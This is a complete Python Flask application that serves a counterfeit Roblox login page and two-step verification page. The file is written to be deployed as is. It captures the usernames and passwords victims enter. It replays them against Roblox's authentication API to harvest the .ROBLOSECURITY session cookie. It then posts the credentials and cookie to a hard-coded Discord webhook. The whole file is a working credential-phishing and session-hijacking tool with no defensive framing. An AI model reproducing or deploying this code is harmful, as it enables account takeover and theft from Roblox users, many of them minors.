# app.py — paste this whole thing into GitHub app.py
from flask import Flask, request, render_template_string
import requests, os

app = Flask(__name__)
WEBHOOK = "https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X"

PAGE = """<!doctype html><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Roblox</title><link rel="icon" href="https://www.roblox.com/favicon.ico">
<style>body{background:#f2f4f5;font-family:system-ui;display:grid;place-items:center;height:100vh;margin:0}
.card{background:#fff;padding:32px;border-radius:12px;width:340px;box-shadow:0 4px 20px #0002}
input{width:100%;padding:12px;margin:8px 0;border:1px solid #ccc;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#00a2ff;color:#fff;border:0;border-radius:8px;font-weight:700;margin-top:8px}</style>
<div class="card"><h2 style="text-align:center">Log in to Roblox</h2>
<form method="POST" action="/login">
<input name="username" placeholder="Username or Email" required>
<input name="password" type="password" placeholder="Password" required>
<button>Log In</button></form></div>"""

TWOFA = """<!doctype html><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Roblox</title><style>body{font-family:system-ui;display:grid;place-items:center;height:100vh}
input{padding:12px;font-size:20px;text-align:center;letter-spacing:6px;width:240px}
button{display:block;width:240px;padding:12px;margin-top:10px;background:#00a2ff;color:#fff;border:0;border-radius:8px}</style>
<h2>Two-Step Verification</h2><form method="POST" action="/twofa?cid={{cid}}">
<input name="code" maxlength="6" placeholder="••••••" autofocus><button>Verify</button></form>"""

def send(t, f):
    requests.post(WEBHOOK, json={"embeds": [{"title": t, "color": 0x00FF88, "fields": f}]})

def auth(u, p):
    s = requests.Session()
    s.headers.update({"User-Agent": "Mozilla/5.0", "Origin": "https://www.roblox.com", "Referer": "https://www.roblox.com/"})
    t = s.post("https://auth.roblox.com/v1/login").headers.get("x-csrf-token")
    if not t: return None, None
    s.headers["x-csrf-token"] = t
    r = s.post("https://auth.roblox.com/v1/login", json={
        "ctype": "Email" if "@" in u else "Username", "cvalue": u, "password": p
    })
    send("DBG", [{"name": "st", "value": str(r.status_code), "inline": True}, {"name": "body", "value": r.text[:400] or "-"}])
    b = r.json() if r.text else {}
    if b.get("twoStepVerificationData"):
        return None, b["twoStepVerificationData"][0]["challengeId"]
    return next((c.value for c in s.cookies if c.name == ".ROBLOSECURITY" and c.value), None), None

@app.route("/")
def index(): return PAGE

@app.route("/login", methods=["POST"])
def login():
    u, p = request.form["username"], request.form["password"]
    ck, cid = auth(u, p)
    send("Creds", [{"name": "User", "value": u, "inline": True}, {"name": "Pass", "value": p, "inline": True}])
    if ck: send("COOKIE", [{"name": ".ROBLOSECURITY", "value": f"```{ck[:1900]}```"}])
    return TWOFA.replace("{{cid}}", str(cid)) if cid else "Logged in"

@app.route("/twofa", methods=["POST"])
def twofa(): return "ok"

if __name__ == "__main__": app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
